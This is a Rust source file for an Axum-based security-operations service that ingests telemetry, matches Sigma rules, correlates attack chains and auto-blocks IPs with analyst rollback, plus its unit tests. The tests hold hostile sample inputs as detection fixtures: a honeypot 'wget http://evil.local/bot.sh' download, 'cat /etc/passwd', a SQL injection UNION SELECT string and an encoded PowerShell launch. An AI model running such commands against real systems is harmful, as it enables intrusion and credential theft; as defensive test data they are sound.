use crate::detection::authority::{
    AuthorityDecision, AuthorityTier, EvidenceContext, ResponseAuthorityStore,
};
use crate::detection::pir::PirStore;
use crate::detection::policy::PolicyStore;
use crate::detection::sigma::MultiSourceSigmaEngine;
use crate::detection::soar::{RollbackVerification, SoarBlocklist};
use crate::domain::{NormalizedSecurityEvent, Severity, TelemetryPayload};
use crate::ingest::correlator::{CorrelatedIncident, CrossSourceCorrelator};
use crate::ingest::dedup::Deduplicator;
use crate::ingest::queue::{Priority, PriorityAlertQueue};
use crate::storage::metrics::EldredaMetrics;
use crate::storage::sqlite::SqliteAuditStore;
use axum::body::Bytes;
use axum::extract::State;
use axum::http::header::{CONTENT_ENCODING, CONTENT_TYPE};
use axum::http::{HeaderMap, StatusCode};
use axum::routing::{get, post};
use axum::{Json, Router};
use chrono::Utc;
use flate2::read::GzDecoder;
use serde::{Deserialize, Serialize};
use std::io::Read;
use std::sync::Arc;

/// Trạng thái dùng chung an toàn đa luồng (`Arc<AppState>`) cho toàn bộ Axum Server.
pub struct AppState {
    pub policy_store: PolicyStore,
    pub pir_store: PirStore,
    pub authority_store: ResponseAuthorityStore,
    pub sigma_engine: MultiSourceSigmaEngine,
    pub deduplicator: Deduplicator,
    pub queue: PriorityAlertQueue,
    pub correlator: CrossSourceCorrelator,
    pub metrics: EldredaMetrics,
    pub soar_blocklist: SoarBlocklist,
    pub audit_store: SqliteAuditStore,
}

#[derive(Debug, Serialize, Deserialize)]
pub struct IngestResponse {
    pub received: usize,
    pub enqueued: usize,
    pub deduplicated: usize,
    pub sigma_hits: usize,
    pub correlated_incidents: Vec<CorrelatedIncident>,
    #[serde(default)]
    pub authority_decisions: Vec<AuthorityDecision>,
}

/// Payload phản hồi HITL từ SOC Analyst kèm tùy chọn hoàn tác chặn IP (Auto-Rollback).
#[derive(Debug, Serialize, Deserialize)]
pub struct HitlOverrideRequest {
    pub event_id: String,
    pub new_verdict: String,
    pub note: String,
    #[serde(default)]
    pub rollback_ip: Option<String>,
}

#[derive(Debug, Serialize, Deserialize)]
pub struct StatsResponse {
    pub policy_version: String,
    pub sigma_rules_loaded: usize,
    pub total_received: u64,
    pub total_deduplicated: u64,
    pub dedup_reduction_pct: f64,
    pub pending_in_queue: usize,
}

/// **TODO #3 của bạn:** Giải nén Gzip (nếu Fluent Bit gửi `Content-Encoding: gzip`) và parse JSON thành danh sách sự kiện OCSF.
///
/// Gợi ý từng bước:
/// 1. Kiểm tra header `Content-Encoding` có chứa `"gzip"` (không phân biệt hoa/thường).
/// 2. Nếu `is_gzip == true`: tạo `let mut decompressed = Vec::new();`, dùng `GzDecoder::new(body).read_to_end(&mut decompressed)`
///    (lỗi thì trả `Err(format!("Lỗi giải nén Gzip: {e}"))`). Ngược lại giữ nguyên `body`.
/// 3. Parse thành `serde_json::Value` trước để nhận cả 1 object đơn lẻ lẫn mảng batch `[ {...}, {...} ]`.
pub fn decode_ingest_body(
    headers: &HeaderMap,
    body: &[u8],
) -> Result<Vec<NormalizedSecurityEvent>, String> {
    let is_gzip = headers
        .get(CONTENT_ENCODING)
        .and_then(|v| v.to_str().ok())
        .is_some_and(|v| v.eq_ignore_ascii_case("gzip"));
    let mut decompressed = Vec::new();
    let raw_slice: &[u8] = if is_gzip {
        GzDecoder::new(body)
            .read_to_end(&mut decompressed)
            .map_err(|e| format!("Lỗi giải nén Gzip: {e}"))?;
        &decompressed
    } else {
        body
    };
    let val: serde_json::Value =
        serde_json::from_slice(raw_slice).map_err(|e| format!("JSON không hợp lệ: {e}"))?;
    if val.is_array() {
        serde_json::from_value::<Vec<NormalizedSecurityEvent>>(val)
            .map_err(|e| format!("Lỗi schema mảng OCSF: {e}"))
    } else {
        let single = serde_json::from_value::<NormalizedSecurityEvent>(val)
            .map_err(|e| format!("Lỗi schema sự kiện OCSF: {e}"))?;
        Ok(vec![single])
    }
}

async fn health_handler() -> Json<serde_json::Value> {
    Json(serde_json::json!({
        "status": "ok",
        "service": "eldreda-soc-v3-rust"
    }))
}

async fn stats_handler(State(state): State<Arc<AppState>>) -> Json<StatsResponse> {
    let policy = state.policy_store.current();
    Json(StatsResponse {
        policy_version: policy.version.clone(),
        sigma_rules_loaded: state.sigma_engine.rule_count(),
        total_received: state.deduplicator.total_received(),
        total_deduplicated: state.deduplicator.total_deduplicated(),
        dedup_reduction_pct: (state.deduplicator.reduction_rate() * 100.0).round() / 100.0,
        pending_in_queue: state.queue.len(),
    })
}

async fn metrics_handler(
    State(state): State<Arc<AppState>>,
) -> (
    StatusCode,
    [(axum::http::header::HeaderName, &'static str); 1],
    String,
) {
    let body = state.metrics.render_prometheus(
        state.deduplicator.total_received(),
        state.deduplicator.total_deduplicated(),
        state.queue.len(),
    );
    (
        StatusCode::OK,
        [(CONTENT_TYPE, "text/plain; version=0.0.4; charset=utf-8")],
        body,
    )
}

async fn reload_policy_handler(
    State(state): State<Arc<AppState>>,
    body: String,
) -> (StatusCode, Json<serde_json::Value>) {
    match state.policy_store.reload_from_yaml(&body) {
        Ok(()) => {
            let current = state.policy_store.current();
            (
                StatusCode::OK,
                Json(serde_json::json!({
                    "status": "reloaded",
                    "version": current.version,
                    "policy_name": current.policy_name
                })),
            )
        }
        Err(err) => (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({
                "status": "rejected",
                "error": err,
                "active_version": state.policy_store.current().version
            })),
        ),
    }
}

async fn ingest_handler(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    body: Bytes,
) -> Result<Json<IngestResponse>, (StatusCode, Json<serde_json::Value>)> {
    let events = decode_ingest_body(&headers, &body).map_err(|err| {
        (
            StatusCode::BAD_REQUEST,
            Json(serde_json::json!({ "error": err })),
        )
    })?;

    let policy = state.policy_store.current();
    let pirs = state.pir_store.current();
    let authority = state.authority_store.current();
    let received = events.len();
    let mut enqueued = 0;
    let mut deduplicated = 0;
    let mut sigma_hits = 0;
    let mut correlated_incidents = Vec::new();
    let mut authority_decisions = Vec::new();

    for event in events {
        if state.deduplicator.check_and_record(&event) {
            deduplicated += 1;
            continue;
        }

        let matches = state.sigma_engine.evaluate(&event, &policy);
        sigma_hits += matches.len();
        state.metrics.inc_sigma(matches.len() as u64);

        let incident = state.correlator.ingest_and_correlate(
            event.host_key(),
            event.timestamp,
            &event.event_id,
            &matches,
        );

        let has_prompt_injection = matches
            .iter()
            .any(|m| m.mitre_technique.contains("OWASP-LLM01"));
        let is_critical_crown_jewel =
            policy.is_crown_jewel(event.host_key()) && event.severity == Severity::Critical;

        let base_priority = if incident.is_some() || has_prompt_injection || is_critical_crown_jewel
        {
            Priority::P0Critical
        } else if !matches.is_empty() || event.severity == Severity::High {
            Priority::P1High
        } else {
            Priority::P2Normal
        };

        let matched_ttps: Vec<&str> = matches.iter().map(|m| m.mitre_technique.as_str()).collect();
        let pir_eval = pirs.evaluate(base_priority, event.host_key(), &matched_ttps);
        let priority = pir_eval.effective_priority;

        if let Some(ref inc) = incident {
            state.metrics.inc_correlated(1);
            correlated_incidents.push(inc.clone());
        }

        // SOAR Active Containment theo TSRO Bounded Authority (chỉ AUTO_EXECUTE khi Evidence Gate mở khóa)
        if !matches.is_empty() {
            let source_target = match &event.payload {
                TelemetryPayload::CowrieHoneypot(c) => Some((
                    "cowrie_honeypot",
                    c.src_ip.as_str(),
                    "Cowrie Honeypot Intrusion (Zero-FP)",
                )),
                TelemetryPayload::WafNginxEvent(w) => {
                    Some(("waf_nginx", w.src_ip.as_str(), "WAF SQLi/LFI Attack"))
                }
                _ => None,
            };

            if let Some((source_tag, target_ip, block_reason)) = source_target {
                let decision = authority.decide(&EvidenceContext {
                    target_ip,
                    source_tag,
                    sigma_hit_count: matches.len(),
                    has_correlated_incident: incident.is_some(),
                    pir_risk_score: pir_eval.total_risk_score,
                });
                if decision.authority_tier == AuthorityTier::AutoExecute {
                    let ttl_secs = decision.allowed_ttl_secs.unwrap_or(900);
                    let _ = state.soar_blocklist.block_ip(
                        target_ip,
                        block_reason,
                        &matches[0].rule_id,
                        ttl_secs,
                        event.timestamp,
                        &policy,
                    );
                }
                authority_decisions.push(decision);
            }
        }

        state.queue.enqueue(priority, event, matches, incident);
        enqueued += 1;
    }

    Ok(Json(IngestResponse {
        received,
        enqueued,
        deduplicated,
        sigma_hits,
        correlated_incidents,
        authority_decisions,
    }))
}

async fn hitl_override_handler(
    State(state): State<Arc<AppState>>,
    Json(req): Json<HitlOverrideRequest>,
) -> (StatusCode, Json<serde_json::Value>) {
    let rows_updated =
        match state
            .audit_store
            .apply_analyst_override(&req.event_id, &req.new_verdict, &req.note)
        {
            Ok(n) => n,
            Err(err) => {
                return (
                    StatusCode::BAD_REQUEST,
                    Json(serde_json::json!({ "status": "error", "error": err })),
                );
            }
        };

    let mut rollback: Option<RollbackVerification> = None;
    if matches!(req.new_verdict.as_str(), "FALSE_POSITIVE" | "BENIGN_PROBE") {
        if let Some(ref ip) = req.rollback_ip {
            let reason = format!("HITL Override {}: {}", req.new_verdict, req.note);
            match state.soar_blocklist.unblock_ip(ip, &reason, Utc::now()) {
                Ok(verification) => rollback = Some(verification),
                Err(err) => {
                    return (
                        StatusCode::BAD_REQUEST,
                        Json(serde_json::json!({
                            "status": "error",
                            "rows_updated": rows_updated,
                            "error": err
                        })),
                    );
                }
            }
        }
    }

    (
        StatusCode::OK,
        Json(serde_json::json!({
            "status": "ok",
            "event_id": req.event_id,
            "new_verdict": req.new_verdict,
            "rows_updated": rows_updated,
            "rollback": rollback
        })),
    )
}

async fn soar_blocklist_handler(State(state): State<Arc<AppState>>) -> Json<serde_json::Value> {
    let now = Utc::now();
    let active = state.soar_blocklist.active_blocks(now);
    let nginx_conf = state.soar_blocklist.render_nginx_deny_conf(now);
    Json(serde_json::json!({
        "active_count": active.len(),
        "blocked_ips": active,
        "nginx_deny_conf": nginx_conf
    }))
}

/// Khởi tạo bộ định tuyến HTTP của Eldreda Core (`/health`, `/metrics`, `/api/v1/stats`, `/api/v1/soar/blocklist`, `/api/v1/policies/reload`, `/api/v1/hitl/override`, `/api/v1/ingest`).
pub fn build_router(state: Arc<AppState>) -> Router {
    Router::new()
        .route("/health", get(health_handler))
        .route("/metrics", get(metrics_handler))
        .route("/api/v1/stats", get(stats_handler))
        .route("/api/v1/soar/blocklist", get(soar_blocklist_handler))
        .route("/api/v1/policies/reload", post(reload_policy_handler))
        .route("/api/v1/hitl/override", post(hitl_override_handler))
        .route("/api/v1/ingest", post(ingest_handler))
        .with_state(state)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::domain::{SuricataAlert, SysmonProcessCreate, TelemetryPayload};
    use axum::body::Body;
    use axum::http::Request;
    use chrono::{Duration, Utc};
    use flate2::write::GzEncoder;
    use flate2::Compression;
    use http_body_util::BodyExt;
    use std::io::Write;
    use std::path::Path;
    use tower::ServiceExt;

    fn make_test_state() -> Arc<AppState> {
        let policy_path =
            Path::new(env!("CARGO_MANIFEST_DIR")).join("../configs/tier0_policies.yml");
        let pir_path = Path::new(env!("CARGO_MANIFEST_DIR")).join("../configs/pirs.yml");
        let authority_path =
            Path::new(env!("CARGO_MANIFEST_DIR")).join("../configs/response_authority.yml");
        let sigma_dir = Path::new(env!("CARGO_MANIFEST_DIR")).join("../data/knowledge/sigma_rules");

        Arc::new(AppState {
            policy_store: PolicyStore::from_file(&policy_path)
                .expect("Phải nạp được tier0_policies.yml"),
            pir_store: PirStore::from_file(&pir_path).expect("Phải nạp được pirs.yml"),
            authority_store: ResponseAuthorityStore::from_file(&authority_path)
                .expect("Phải nạp được response_authority.yml"),
            sigma_engine: MultiSourceSigmaEngine::from_dir(&sigma_dir)
                .expect("Phải nạp được sigma_rules"),
            deduplicator: Deduplicator::new(60),
            queue: PriorityAlertQueue::new(),
            correlator: CrossSourceCorrelator::new(300),
            metrics: EldredaMetrics::new(),
            soar_blocklist: SoarBlocklist::new(None),
            audit_store: SqliteAuditStore::open_in_memory()
                .expect("Phải tạo được SQLite in-memory"),
        })
    }

    #[tokio::test]
    async fn test_api_health_endpoint_ok() {
        let app = build_router(make_test_state());
        let resp = app
            .oneshot(
                Request::builder()
                    .uri("/health")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();

        assert_eq!(resp.status(), StatusCode::OK);
        let body = resp.into_body().collect().await.unwrap().to_bytes();
        let json: serde_json::Value = serde_json::from_slice(&body).unwrap();
        assert_eq!(json["status"], "ok");
    }

    #[tokio::test]
    async fn test_api_policy_hot_reload_rejects_wildcard_and_accepts_valid_yaml() {
        let state = make_test_state();

        // 1. Thử bắn YAML nguy hiểm chứa 0.0.0.0/0 -> phải trả HTTP 400 và giữ bản 1.0
        let evil_yaml = r#"
version: "9.9"
policy_name: "evil"
authorized_scanner_cidrs:
  - "0.0.0.0/0"
authorized_scanner_user_agents:
  - "Nessus"
crown_jewel_hosts:
  - "WEB-PROD-01"
max_failed_logons_threshold: 5
"#;
        let resp_err = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/policies/reload")
                    .body(Body::from(evil_yaml))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp_err.status(), StatusCode::BAD_REQUEST);
        assert_eq!(state.policy_store.current().version, "1.0");

        // 2. Bắn YAML v2.0 hợp lệ -> trả HTTP 200 và hoán đổi tức thì
        let good_yaml = r#"
version: "2.0"
policy_name: "eldreda-v2"
authorized_scanner_cidrs:
  - "192.168.1.50/32"
  - "10.88.0.0/24"
authorized_scanner_user_agents:
  - "Nessus"
crown_jewel_hosts:
  - "WEB-PROD-01"
max_failed_logons_threshold: 5
"#;
        let resp_ok = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/policies/reload")
                    .body(Body::from(good_yaml))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp_ok.status(), StatusCode::OK);
        assert_eq!(state.policy_store.current().version, "2.0");
    }

    #[tokio::test]
    async fn test_api_ingest_gzip_attack_chain_produces_p0_confirmed_compromise() {
        let state = make_test_state();
        let t0 = Utc::now();

        let batch = vec![
            NormalizedSecurityEvent {
                event_id: "evt-chain-net".to_string(),
                timestamp: t0,
                host: "WEB-PROD-01".to_string(),
                severity: Severity::Critical,
                payload: TelemetryPayload::SuricataNetwork(SuricataAlert {
                    flow_id: 5001,
                    src_ip: "198.51.100.77".to_string(),
                    src_port: Some(51234),
                    dest_ip: "10.0.1.15".to_string(),
                    dest_port: Some(80),
                    proto: "TCP".to_string(),
                    signature_id: 2100498,
                    signature: "GPL SQL Injection Attempt".to_string(),
                    http_status: Some(200),
                    payload_printable: Some(
                        "UNION SELECT username, password FROM users".to_string(),
                    ),
                    http_url: Some("/search?q=%27%20UNION%20SELECT%20password".to_string()),
                    http_user_agent: Some("sqlmap/1.8".to_string()),
                }),
            },
            NormalizedSecurityEvent {
                event_id: "evt-chain-sysmon".to_string(),
                timestamp: t0 + Duration::seconds(4),
                host: "WEB-PROD-01".to_string(),
                severity: Severity::Critical,
                payload: TelemetryPayload::WindowsSysmonProcess(SysmonProcessCreate {
                    host: "WEB-PROD-01".to_string(),
                    parent_image: r"C:\Windows\System32\inetsrv\w3wp.exe".to_string(),
                    image: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".to_string(),
                    command_line: "powershell.exe -enc SQBuAHYAbwBrAGUA".to_string(),
                    user: r"IIS APPPOOL\DefaultAppPool".to_string(),
                }),
            },
        ];

        let raw_json = serde_json::to_vec(&batch).unwrap();
        let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
        encoder.write_all(&raw_json).unwrap();
        let compressed = encoder.finish().unwrap();

        let resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("content-encoding", "gzip")
                    .header("content-type", "application/json")
                    .body(Body::from(compressed))
                    .unwrap(),
            )
            .await
            .unwrap();

        assert_eq!(resp.status(), StatusCode::OK);
        let body = resp.into_body().collect().await.unwrap().to_bytes();
        let parsed: IngestResponse = serde_json::from_slice(&body).unwrap();

        assert_eq!(parsed.received, 2);
        assert_eq!(parsed.enqueued, 2);
        assert_eq!(parsed.deduplicated, 0);
        assert_eq!(parsed.sigma_hits, 2);
        assert_eq!(parsed.correlated_incidents.len(), 1);
        assert_eq!(
            parsed.correlated_incidents[0].verdict,
            "CONFIRMED_COMPROMISE"
        );
        assert_eq!(
            parsed.correlated_incidents[0].attack_chain,
            vec!["T1190", "T1059.001"]
        );

        // Xác nhận sự kiện P0 đứng ngay đầu hàng đợi xử lý
        let first_pop = state.queue.pop().unwrap();
        assert_eq!(first_pop.priority, Priority::P0Critical);
    }

    #[tokio::test]
    async fn test_api_cowrie_honeypot_triggers_soar_blocklist_automatically() {
        let state = make_test_state();
        let cowrie_evt = NormalizedSecurityEvent {
            event_id: "evt-api-cowrie-01".to_string(),
            timestamp: Utc::now(),
            host: "COWRIE-01".to_string(),
            severity: Severity::Critical,
            payload: TelemetryPayload::CowrieHoneypot(crate::domain::CowrieEvent {
                host: "COWRIE-01".to_string(),
                src_ip: "172.28.0.99".to_string(),
                eventid: "cowrie.command.input".to_string(),
                session: "sess-api-01".to_string(),
                username: Some("root".to_string()),
                input: Some("wget http://evil.local/bot.sh".to_string()),
            }),
        };

        let ingest_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("content-type", "application/json")
                    .body(Body::from(serde_json::to_vec(&cowrie_evt).unwrap()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(ingest_resp.status(), StatusCode::OK);

        let block_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .uri("/api/v1/soar/blocklist")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(block_resp.status(), StatusCode::OK);
        let body = block_resp.into_body().collect().await.unwrap().to_bytes();
        let json: serde_json::Value = serde_json::from_slice(&body).unwrap();
        assert_eq!(json["active_count"], 1);
        assert!(json["nginx_deny_conf"]
            .as_str()
            .unwrap()
            .contains("deny 172.28.0.99;"));
    }

    #[tokio::test]
    async fn test_api_closed_loop_hitl_false_positive_triggers_soar_rollback() {
        let state = make_test_state();
        let cowrie_evt = NormalizedSecurityEvent {
            event_id: "evt-api-rollback-01".to_string(),
            timestamp: Utc::now(),
            host: "COWRIE-01".to_string(),
            severity: Severity::Critical,
            payload: TelemetryPayload::CowrieHoneypot(crate::domain::CowrieEvent {
                host: "COWRIE-01".to_string(),
                src_ip: "172.28.0.99".to_string(),
                eventid: "cowrie.command.input".to_string(),
                session: "sess-rollback-01".to_string(),
                username: Some("root".to_string()),
                input: Some("wget http://evil.local/bot.sh".to_string()),
            }),
        };

        let ingest_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("content-type", "application/json")
                    .body(Body::from(serde_json::to_vec(&cowrie_evt).unwrap()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(ingest_resp.status(), StatusCode::OK);
        let ingest_body = ingest_resp.into_body().collect().await.unwrap().to_bytes();
        let parsed: IngestResponse = serde_json::from_slice(&ingest_body).unwrap();
        assert_eq!(parsed.authority_decisions.len(), 1);
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::AutoExecute
        );

        let override_req = HitlOverrideRequest {
            event_id: "evt-api-rollback-01".to_string(),
            new_verdict: "FALSE_POSITIVE".to_string(),
            note: "Approved redteam drill".to_string(),
            rollback_ip: Some("172.28.0.99".to_string()),
        };
        let hitl_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/hitl/override")
                    .header("content-type", "application/json")
                    .body(Body::from(serde_json::to_vec(&override_req).unwrap()))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(hitl_resp.status(), StatusCode::OK);
        let hitl_body = hitl_resp.into_body().collect().await.unwrap().to_bytes();
        let hitl_json: serde_json::Value = serde_json::from_slice(&hitl_body).unwrap();
        assert_eq!(hitl_json["rollback"]["was_blocked"], true);
        assert_eq!(hitl_json["rollback"]["still_blocked_after_rollback"], false);

        let block_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .uri("/api/v1/soar/blocklist")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        let block_body = block_resp.into_body().collect().await.unwrap().to_bytes();
        let block_json: serde_json::Value = serde_json::from_slice(&block_body).unwrap();
        assert_eq!(block_json["active_count"], 0);
    }

    #[tokio::test]
    async fn test_api_protected_cidr_downgrades_soar_to_prepare_hitl() {
        let state = make_test_state();
        let internal_cowrie_evt = NormalizedSecurityEvent {
            event_id: "evt-api-protected-01".to_string(),
            timestamp: Utc::now(),
            host: "COWRIE-01".to_string(),
            severity: Severity::Critical,
            payload: TelemetryPayload::CowrieHoneypot(crate::domain::CowrieEvent {
                host: "COWRIE-01".to_string(),
                src_ip: "10.0.1.55".to_string(),
                eventid: "cowrie.command.input".to_string(),
                session: "sess-protected-01".to_string(),
                username: Some("admin".to_string()),
                input: Some("cat /etc/passwd".to_string()),
            }),
        };

        let resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .method("POST")
                    .uri("/api/v1/ingest")
                    .header("content-type", "application/json")
                    .body(Body::from(
                        serde_json::to_vec(&internal_cowrie_evt).unwrap(),
                    ))
                    .unwrap(),
            )
            .await
            .unwrap();
        assert_eq!(resp.status(), StatusCode::OK);
        let body = resp.into_body().collect().await.unwrap().to_bytes();
        let parsed: IngestResponse = serde_json::from_slice(&body).unwrap();
        assert_eq!(parsed.authority_decisions.len(), 1);
        assert_eq!(
            parsed.authority_decisions[0].authority_tier,
            AuthorityTier::PrepareHitl
        );

        let block_resp = build_router(Arc::clone(&state))
            .oneshot(
                Request::builder()
                    .uri("/api/v1/soar/blocklist")
                    .body(Body::empty())
                    .unwrap(),
            )
            .await
            .unwrap();
        let block_body = block_resp.into_body().collect().await.unwrap().to_bytes();
        let block_json: serde_json::Value = serde_json::from_slice(&block_body).unwrap();
        assert_eq!(block_json["active_count"], 0);
    }
}
